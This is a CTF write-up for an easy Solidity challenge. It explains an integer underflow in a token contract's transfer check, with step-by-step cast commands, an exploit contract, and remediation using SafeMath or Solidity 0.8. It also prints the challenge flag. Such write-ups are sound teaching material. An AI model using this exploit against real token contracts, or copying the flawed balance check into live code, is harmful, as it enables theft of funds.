# 🐷 Challenge 2: Broken Piggybank

| Field | Value |
|-------|-------|
| **Difficulty** | 🟢 Easy |
| **Category** | Blockchain / Smart Contract |
| **OWASP Reference** | SC09:2026 — Integer Overflow and Underflow |
| **Points** | 150 |
| **Flag** | `COMPFEST18(und3rfl0w_m4k3s_y0u_r1ch)` |

---

## 📋 Challenge Description

> *The PiggybankToken contract is the latest and greatest token on the blockchain. You start with 0 tokens. Can you somehow acquire more than 1000 tokens to break the piggybank?*
>
> *Hint: Sometimes, having nothing and giving something away makes you the richest person in the world.*
>
> *Author: Problem Setter Team*

Players are given a funded wallet and access to a `PiggybankToken` contract compiled with **Solidity 0.7.6**. The player starts with **0 tokens** and must obtain more than **1,000 tokens** (with 18 decimals) to solve the challenge.

---

## 🔍 Source Code Analysis

### PiggybankToken.sol

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;

contract PiggybankToken {
    string public name = "PiggybankToken";
    string public symbol = "PBT";
    uint8 public decimals = 18;
    mapping(address => uint256) public balances;
    uint256 public totalSupply;

    constructor() {
        totalSupply = 1000 * 10**uint256(decimals);
        balances[msg.sender] = totalSupply;
    }

    function balanceOf(address _owner) public view returns (uint256) {
        return balances[_owner];
    }

    function transfer(address _to, uint256 _amount) public returns (bool) {
        require(balances[msg.sender] - _amount >= 0, "Insufficient balance");
        balances[msg.sender] -= _amount;
        balances[_to] += _amount;
        return true;
    }
}
```

### Setup.sol

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;

import "./PiggybankToken.sol";

contract Setup {
    PiggybankToken public token;
    address public player;

    constructor() {
        token = new PiggybankToken();
    }

    function setPlayer(address _player) public {
        require(player == address(0), "Player already set");
        player = _player;
    }

    function isSolved() public view returns (bool) {
        return token.balanceOf(player) > 1000 * 10**18;
    }
}
```

---

## 🐛 Vulnerability Identification

**OWASP SC09:2026 — Integer Overflow and Underflow**

The critical vulnerability is in the `transfer()` function, specifically this line:

```solidity
require(balances[msg.sender] - _amount >= 0, "Insufficient balance");
```

### Why is this always true?

In Solidity `<0.8.0`, the `uint256` type is an **unsigned** integer. Unsigned integers **cannot be negative**. When you compute `uint256(0) - uint256(1)`, the result doesn't become `-1` — instead, it **wraps around** (underflows) to:

$$2^{256} - 1 = 115792089237316195423570985008687907853269984665640564039457584007913129639935$$

Since this is a `uint256`, the result is **always ≥ 0**. The `require` check is **completely useless** — it will never revert!

### The Underflow

```
Player balance: 0
Transfer amount: 1

Computation: balances[player] -= 1
           = 0 - 1
           = 2^256 - 1  (underflow!)
           = 115792089237316195423570985008687907853269984665640564039457584007913129639935
```

After this single transfer, the player has an astronomically large token balance — far exceeding the 1,000 token threshold required by `isSolved()`.

### Timeline Context

- **Before Solidity 0.8.0** (released Feb 2021): Arithmetic operations silently wrap on overflow/underflow. Developers had to use `SafeMath` library manually.
- **Solidity 0.8.0+**: Arithmetic operations revert on overflow/underflow by default. Developers must explicitly use `unchecked { }` blocks to opt out of safety checks.

---

## 🎯 Step-by-Step Exploitation

### Step 1: Register as player

Call `setPlayer(player_address)` on the Setup contract to register your address.

### Step 2: Trigger the underflow

Call `transfer(any_address, 1)` on the PiggybankToken contract. Since the player's balance is 0, subtracting 1 causes an underflow to `2^256 - 1`.

```bash
# Transfer 1 token (raw, in wei-equivalent) to any address
cast send $TOKEN_ADDR "transfer(address,uint256)" $ANY_ADDR 1 \
    --private-key $PLAYER_KEY --rpc-url $RPC_URL
```

### Step 3: Verify

```bash
# Check player balance
cast call $TOKEN_ADDR "balanceOf(address)" $PLAYER_ADDR --rpc-url $RPC_URL
# Returns: 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff

# Check if solved
cast call $SETUP_ADDR "isSolved()" --rpc-url $RPC_URL
# Returns: true
```

---

## 💻 Exploit Contract (Exploit.sol)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;

import "./contracts/Setup.sol";

contract Exploit {
    constructor(address _setup) {
        Setup setup = Setup(_setup);

        // 1. Register this contract as the player
        //    isSolved() checks token.balanceOf(player)
        setup.setPlayer(address(this));

        // 2. Get the token contract
        PiggybankToken token = setup.token();

        // 3. Exploit: transfer 1 token with 0 balance → underflow!
        //    balances[this] = 0
        //    0 - 1 = 2^256 - 1 (wraps around — no SafeMath, no Solidity 0.8+ checks)
        token.transfer(address(0xdead), 1);

        // 4. Verify the challenge is solved
        require(setup.isSolved(), "Exploit failed");
    }
}
```

### Deploy & Run

```bash
# Single command — constructor auto-registers as player and triggers underflow
forge create Exploit.sol:Exploit \
  --rpc-url $RPC_URL \
  --private-key $PLAYER_KEY \
  --broadcast \
  --constructor-args $SETUP_ADDR

# Verify
cast call $SETUP_ADDR "isSolved()" --rpc-url $RPC_URL
```

---

## 🛡️ Remediation

### 1. Upgrade to Solidity ≥ 0.8.0

Modern Solidity has **built-in overflow/underflow protection**. The same code compiled with `^0.8.0` would automatically revert:

```solidity
pragma solidity ^0.8.0;

function transfer(address _to, uint256 _amount) public returns (bool) {
    // This will automatically revert if balances[msg.sender] < _amount
    balances[msg.sender] -= _amount;
    balances[_to] += _amount;
    return true;
}
```

### 2. Use SafeMath (for Solidity < 0.8.0)

```solidity
using SafeMath for uint256;

function transfer(address _to, uint256 _amount) public returns (bool) {
    balances[msg.sender] = balances[msg.sender].sub(_amount); // Reverts on underflow
    balances[_to] = balances[_to].add(_amount);
    return true;
}
```

### 3. Proper balance check

Even without SafeMath, a proper require statement would prevent this:

```solidity
require(balances[msg.sender] >= _amount, "Insufficient balance"); // Correct check
```

The original `require(balances[msg.sender] - _amount >= 0)` is flawed because the subtraction happens **before** the comparison, and the result of unsigned subtraction is always ≥ 0.

---

## 📚 References

- [OWASP SC09:2026 — Integer Overflow and Underflow](https://scs.owasp.org/sctop10/)
- [SWC-101: Integer Overflow and Underflow](https://swcregistry.io/docs/SWC-101)
- [Solidity 0.8.0 Breaking Changes — Checked Arithmetic](https://docs.soliditylang.org/en/v0.8.0/080-breaking-changes.html)
- [OpenZeppelin SafeMath](https://docs.openzeppelin.com/contracts/2.x/api/math)
- [BEC Token Attack (CVE-2018-10299)](https://medium.com/@peckshield/alert-new-batchoverflow-bug-in-multiple-erc20-smart-contracts-cve-2018-10299-511067db6536) — Real-world integer overflow exploit
